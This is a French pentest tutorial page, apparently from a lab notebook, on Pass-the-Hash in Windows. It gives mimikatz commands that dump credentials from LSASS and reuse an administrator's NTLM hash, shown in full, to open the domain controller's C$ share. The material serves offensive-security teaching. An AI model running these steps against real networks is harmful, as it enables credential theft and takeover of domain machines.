---
icon: key
---

# Pass-the-Hash sous Windows

Si une machine se connecte à un partage SMB avec une IP au lieu du nom d’hôte, l’authentification passe souvent par NTLM.

Exemple :

```powershell
dir \\172.16.0.10\c$
```

<figure><img src="../../.gitbook/assets/image (3309).png" alt="" width="563"><figcaption></figcaption></figure>

{% hint style="info" %}
Le NTLM (NT LAN Manager) est une suite de protocoles de sécurité développée par Microsoft. Il permet principalement d’authentifier les utilisateurs sur un réseau informatique, c’est-à-dire de vérifier leur identité lorsqu’ils tentent d’accéder à un ordinateur, un serveur ou un dossier partagé. NTLM fonctionne en échangeant des informations chiffrées entre l’utilisateur et le serveur afin d’éviter l’envoi direct du mot de passe sur le réseau. Bien qu’il ait longtemps été utilisé dans les environnements Windows, ce protocole est aujourd’hui progressivement remplacé par Kerberos, considéré comme plus sécurisé et plus performant.
{% endhint %}

Depuis `WS01`, nous voyons que l’accès dépend du contexte déjà chargé en mémoire.

Ici, aucune nouvelle authentification n’est demandée, car le processus réutilise les secrets déjà présents dans `LSASS`.

```bash
 dir \\172.16.0.10\c$
```

<figure><img src="../../.gitbook/assets/image (27).png" alt=""><figcaption></figcaption></figure>

Nous pouvons ensuite injecter le hash NTLM d’un autre compte, par exemple `administrador`.

```bash
.\mimikatz.exe

sekurlsa::logonpasswords
```

<figure><img src="../../.gitbook/assets/image (28).png" alt=""><figcaption></figcaption></figure>

Avec `mimikatz`, nous lançons un Pass-the-Hash.

```bash
sekurlsa::pth /user:administrador /domain:whoami.local /ntlm:a87f3a337d73085c45f9416be5787d86
```

Une nouvelle console s’ouvre dans le contexte de ce compte.

Nous pouvons alors accéder aux ressources du contrôleur de domaine avec cette identité.

```powershell
dir \\172.16.0.100\c$
```

<figure><img src="../../.gitbook/assets/image (30).png" alt=""><figcaption></figcaption></figure>
